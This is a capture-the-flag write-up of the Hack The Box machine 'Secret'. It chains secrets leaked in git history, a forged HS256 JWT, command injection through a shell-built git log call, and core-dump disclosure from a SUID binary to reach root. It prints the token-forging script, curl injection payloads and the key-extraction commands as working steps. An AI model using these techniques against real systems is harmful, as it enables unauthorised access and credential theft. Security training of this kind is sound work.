+++
title = "Secret"
date = 2026-12-04T21:00:00+00:00
draft = false
tags = ["machine", "Linux", "Easy"]
categories = ["HTB"]
[params]
  os = "Linux"
  difficulty = "Easy"
  techniques = "git history secrets, JWT forgery (leaked HS256 secret), command injection, SUID core-dump memory disclosure"
+++
{{< boxinfo os="Linux" difficulty="Easy" type="Machine" techniques="git history secrets, JWT forgery (leaked HS256 secret), command injection, SUID core-dump memory disclosure" >}}

## Synopsis

Secret is an Easy Linux machine built around a Node.js/Express authentication API that helpfully serves its own source code. The source ships with a `.git` directory, and an old commit — "removed .env for security reasons" — still contains the real `TOKEN_SECRET` used to sign the application's JWTs. With the signing key in hand, a token is forged whose `name` claim is `theadmin`, unlocking an admin-only `/api/logs` endpoint. That endpoint concatenates a user-supplied parameter straight into a shell command passed to `exec()`, giving command injection and a reverse shell as `dasith`. Privilege escalation abuses a custom SUID-root binary in `/opt` (`count`) that opens a file as root, reads its contents into memory, and calls `prctl(PR_SET_DUMPABLE, 1)`. Because a direct `/proc/<pid>/fd` read is blocked by the kernel's ptrace check (the process keeps its effective UID as root), the binary is instead run against `/root/.ssh/id_rsa`, paused at its save prompt, and sent `SIGSEGV`. Apport writes a core dump the low-privileged user can read, and `strings` recovers root's private key from the dumped memory, giving a root SSH session.

## Skills Required

- Basic web and API enumeration
- Reading application source and git history
- Understanding of JWT structure and HS256 (symmetric) signing
- Basic Linux privilege escalation (SUID, `/proc`, core dumps)

## Skills Learned

- Recovering secrets removed from a working tree but preserved in git history
- Forging a JWT when the signing secret leaks, and why HS256 makes this possible
- Exploiting OS command injection through an `exec()` call built by string concatenation
- Why `prctl(PR_SET_DUMPABLE)` on a SUID binary is dangerous, and how the kernel's ptrace check blocks a naive `/proc/<pid>/fd` read
- Forcing and reading a SUID process core dump to recover data held in root-owned memory

---

## Enumeration

### Nmap

Three ports were open:

```
22/tcp   open  ssh      OpenSSH 8.2p1 Ubuntu
80/tcp   open  http     nginx 1.18.0 (Ubuntu)
3000/tcp open  http     Node.js (Express)
```

Port 80 served a documentation site ("DUMB Docs"), and port 3000 ran the same application directly — nginx on 80 is simply reverse-proxying the Node app on 3000, so both front the same code. (The `nginx/1.18.0 (Ubuntu)` banner is confirmed by the `Server` header on later API responses.)

### HTTP (80) — DUMBDocs

The landing page documents the API and, at the bottom, offers a download of the application's source code.

![DUMBDocs documentation site on port 80 with the 'download source' link at the bottom of the page](images/secret_dumbdocs-source-download.png)

An application handing out its own source is the strongest lead on the box — it reveals exactly how authentication works and often leaks secrets the developer forgot to strip. The archive (`files.zip`) was downloaded and extracted locally:

```
local-web/
├── .env
├── .git
├── index.js
├── model/
├── node_modules/
├── package.json
└── package-lock.json
```

The `.env` in the working tree held only a placeholder secret:

```
┌─[darkangel3007@parrot]─[~/htb/.../local-web]
└──╼ [★]$ cat .env
DB_CONNECT = 'mongodb://127.0.0.1:27017/auth-web'
TOKEN_SECRET = secret
```

`DB_CONNECT` points at a MongoDB bound to localhost (not directly reachable), and `TOKEN_SECRET` is the key used to sign and verify the app's JWTs. `secret` is obviously a placeholder, not a production key — which raises the question of what the *real* one was, and whether git history still holds it.

The routes confirmed the API surface. `index.js` mounts the routers:

```js
app.use('/api/user', authRoute)
app.use('/api/', privRoute)
app.use('/', webroute)
```

so the auth routes (`/register`, `/login`) live under `/api/user/…`, and a privileged route lives under `/api/…`. Browsing to `/register` returns a 404 because the routes are **POST** handlers on a JSON API, not browsable HTML pages.

---

## Foothold

### git history — recovering the real `TOKEN_SECRET`

The extracted source included a `.git` directory. Its log showed a tell-tale commit:

```
┌─[darkangel3007@parrot]─[~/htb/.../local-web]
└──╼ [★]$ git log --oneline
...
removed .env for security reasons   (67d8da7)
...
```

Removing a secret in a new commit does not erase it from history — the version before the commit is still there. `git show` on that commit revealed the real signing key in the diff:

```
┌─[darkangel3007@parrot]─[~/htb/.../local-web]
└──╼ [★]$ git show 67d8da7a0e53d8fadeb6b36396d86cdcd4f6ec78
...
 DB_CONNECT = 'mongodb://127.0.0.1:27017/auth-web'
-TOKEN_SECRET = gXr67TtoQL8TShUc8XYsK2HvsBYfyQSFCFZe4MQp7gRpFuMkKjcM72CNQN4fMfbZEKx4i7YiWuNAkmuTcdEriCMm9vPAYkhpwPTiuVwVhvwE
+TOKEN_SECRET = secret
```

The commit author (`dasithsv`) also hinted at a likely username on the box: `dasith`.

### JWT forgery — becoming `theadmin`

The privileged route only cares about one claim. The handler reads the `name` from the decoded token and branches on a single comparison:

```js
if (name == 'theadmin'){
    res.json({ creds: { role:"admin", username:"theadmin", desc:"welcome back admin" } })
}
else { ... "you are normal user" ... }
```

The app signs JWTs with `TOKEN_SECRET` and verifies them with the same key — HS256, a symmetric scheme. Normally the signature prevents tampering, but with the real secret recovered, a token can be forged with any claims and the server will accept it as genuine.

First, a normal account was registered and used to log in, to learn the exact token shape:

```
┌─[darkangel3007@parrot]─[~/htb/.../Secret]
└──╼ [★]$ curl -s http://10.129.105.6/api/user/register \
  -H 'Content-Type: application/json' \
  -d '{"name":"darkangel","email":"darkangel@gmail.com","password":"Passw0rd123@"}'
{"user":"darkangel"}
```

(Registration enforces a minimum `name` length and rejects non-public email domains such as `.htb`, so a 6+ character name and a `gmail.com` address were used.) The login endpoint returns the JWT in an `auth-token` response header:

```
┌─[darkangel3007@parrot]─[~/htb/.../Secret]
└──╼ [★]$ curl -si http://10.129.105.6/api/user/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"darkangel@gmail.com","password":"Passw0rd123@"}'
...
auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2YjEz...In0.JkbXrAW8LLo7...
```

Decoding the payload (JWTs are base64url, which plain `base64 -d` cannot decode — `basenc --base64url -d` can) shows the claim structure:

```
┌─[darkangel3007@parrot]─[~/htb/.../Secret]
└──╼ [★]$ echo "$J" | cut -d. -f2 | basenc --base64url -d | jq .
{
  "_id": "6b1317149d552a04762d5a84",
  "name": "darkangel",
  "email": "darkangel@gmail.com",
  "iat": 1796413335
}
```

A short PyJWT script re-signs the same payload with `name` changed to `theadmin`, using the leaked secret:

```python
import jwt
secret = "gXr67TtoQL8TShUc8XYsK2HvsBYfyQSFCFZe4MQp7gRpFuMkKjcM72CNQN4fMfbZEKx4i7YiWuNAkmuTcdEriCMm9vPAYkhpwPTiuVwVhvwE"
token = jwt.encode(
    {"_id":"6b1317149d552a04762d5a84","name":"theadmin","email":"darkangel@gmail.com","iat":1796413335},
    secret, algorithm="HS256")
print(token)
```

> Note: the script must **not** be named `jwt.py`, or `import jwt` picks up the local file instead of the PyJWT library. On PyJWT 2.x, `jwt.encode(...)` requires the `algorithm=` argument and returns a plain string.

Sending the forged token to `/api/priv` returns the admin response:

```
┌─[darkangel3007@parrot]─[~/htb/.../Secret]
└──╼ [★]$ curl -s http://10.129.105.6/api/priv -H "auth-token: $TOKEN" | jq .
{
  "creds": {
    "role": "admin",
    "username": "theadmin",
    "desc": "welcome back admin"
  }
}
```

### Command injection — `/api/logs`

Being `theadmin` unlocks an admin-only `/api/logs` endpoint. Its handler builds a shell command from a user-supplied parameter and passes it to `exec()`:

```js
const getLogs = `git log --oneline ${file}`;
exec(getLogs, (err, output) => { ... res.json(output) ... })
```

`exec()` runs the string through a shell, so a shell metacharacter in `file` breaks out of the intended `git log` command and runs an arbitrary one. The payload is URL-encoded cleanly with `curl -G --data-urlencode`, and the token goes in the `auth-token` header:

```
┌─[darkangel3007@parrot]─[~/htb/.../Secret]
└──╼ [★]$ curl -sv -G "http://10.129.105.6/api/logs" \
    --data-urlencode "file=; whoami" -H "auth-token: $TOKEN" 2>&1 | head -40
...
> GET /api/logs?file=%3b+whoami HTTP/1.1
...
< HTTP/1.1 200 OK
...
"80bf34c fixed typos 🎉\n0c75212 now we can view logs from server 😃\nab3e953 Added the codes\ndasith\n"
```

The `git log --oneline` output is followed by `dasith` — the result of the injected `whoami`, confirming RCE as the `dasith` user.

A bash `/dev/tcp` reverse-shell payload injected the same way caught a shell on a local `nc` listener, which was then upgraded to a PTY with the Python `pty` trick.

`user.txt` retrieved.

---

## Privilege Escalation

### SUID `/opt/count` — core-dump memory disclosure

As `dasith`, enumeration of `/opt` revealed a custom SUID-root binary alongside its source:

```
┌─[dasith@secret]─[/opt]
└──╼ [★]$ ls -la /opt
-rwsr-xr-x 1 root root ... count
-rw-r--r-- 1 root root ... code.c
-rw-r--r-- 1 root root ... valgrind.log
-rw-r--r-- 1 root root ... .code.c.swp
```

Reading `code.c` showed three important facts:

1. It calls `prctl(PR_SET_DUMPABLE, 1)` at startup, deliberately re-enabling core dumps for a SUID process (which the kernel normally disables).
2. In the file-counting branch it `fopen`s the target file (read mode) and **never closes it**.
3. After counting, it prompts the user to save results — **blocking on input** while the file handle stays open.

Because `count` reads the file's contents into its own memory to count words, pointing it at a root-only file loads that file into a root-owned process the attacker can influence.

#### False start: reading `/proc/<pid>/fd`

The obvious first idea is to run `count` against `/root/.ssh/id_rsa`, leave it paused at the save prompt, and read the leaked file descriptor from a second shell:

```
┌─[dasith@secret]─[~]
└──╼ [★]$ ls -la /proc/1476/fd/3
lr-x------ 1 dasith dasith 64 ... /proc/1476/fd/3 -> /root/.ssh/id_rsa
┌─[dasith@secret]─[~]
└──╼ [★]$ cat /proc/1476/fd/3
cat: /proc/1476/fd/3: Permission denied
```

The fd is visible (because `PR_SET_DUMPABLE` makes the process dumpable, which is why `/proc/1476/fd` is even owned by `dasith`), but the read is denied. Opening a `/proc/<pid>/fd/` magic symlink triggers a **ptrace access check** against the target process, which requires the caller's UID to match *all* of the target's UIDs. `count` is SUID and keeps its effective UID as root, so the check fails for `dasith`. The dumpable flag alone is not enough.

#### Forcing a core dump

Instead of reading the fd, the root-owned memory is dumped by crashing the paused process. With `count` still blocked at the save prompt (holding the key in memory), a `SIGSEGV` is sent from a second shell:

```
┌─[dasith@secret]─[~]
└──╼ [★]$ pgrep -x count
1476
┌─[dasith@secret]─[~]
└──╼ [★]$ kill -SIGSEGV 1476
```

Ubuntu's apport catches crashes of SUID binaries and writes a report to `/var/crash/`:

```
┌─[dasith@secret]─[~]
└──╼ [★]$ ls -la /var/crash/
-rw-r----- 1 dasith dasith ... _opt_count.1000.crash
```

The report's `CoreDump:` field is a base64-then-gzip blob (`H4sI…`) — the dumped process memory. Apport's own tool unpacks it, and `strings` pulls the private key out of the dumped memory:

```
┌─[dasith@secret]─[~]
└──╼ [★]$ apport-unpack /var/crash/_opt_count.1000.crash /tmp/crash
┌─[dasith@secret]─[~]
└──╼ [★]$ strings -n 30 /tmp/crash/CoreDump | grep -A40 'BEGIN OPENSSH PRIVATE KEY'
-----BEGIN OPENSSH PRIVATE KEY-----
[...]
-----END OPENSSH PRIVATE KEY-----
```

The recovered key was saved locally, `chmod 600`'d, and used to SSH in as root:

```
┌─[darkangel3007@parrot]─[~/htb/.../Secret]
└──╼ [★]$ ssh -i loot/id_rsa_root root@10.129.105.6
root@secret:~#
```

`root.txt` retrieved.

---

## Summary of Techniques

| Stage | Technique |
|---|---|
| Enumeration | Source download via web app; read `.env`, Express routes; identified JSON API |
| Foothold | `git show` on a "removed .env" commit leaked the real JWT `TOKEN_SECRET` |
| Foothold | Forged an HS256 JWT with `name: theadmin` to reach admin-only `/api/priv` |
| Foothold | OS command injection via `exec("git log --oneline " + file)` on `/api/logs` → reverse shell as `dasith` |
| PrivEsc | SUID `/opt/count` + `PR_SET_DUMPABLE`: `SIGSEGV` the paused process, read root's `id_rsa` from the apport core dump |

---

## Lessons / Takeaways

- **Deleting a secret from a file does not delete it from git.** Any committed `.env`, key or password lives on in history; always check `git log`/`git show` when source includes a `.git` directory.
- **HS256 JWTs are only as strong as the secret.** When the symmetric signing key leaks, every claim becomes attacker-controlled — forging a privileged token is trivial.
- **`exec()` with string concatenation is command injection waiting to happen.** Passing user input into a shell string (rather than an argv array) lets a `;` run arbitrary commands.
- **A `/proc/<pid>/fd` read is gated by a ptrace check, not just file permissions.** A SUID process that keeps euid=root blocks the naive read even when it's dumpable — but `PR_SET_DUMPABLE` opens the alternative of forcing and reading a core dump, which captures whatever sensitive data the process pulled into memory.
- Small terminal fluency paid off throughout: `basenc --base64url -d` for the JWT, `curl -G --data-urlencode` for the injection payload, `pgrep`/`kill` to drive the crash, and `strings | grep` to lift the key from the core dump.
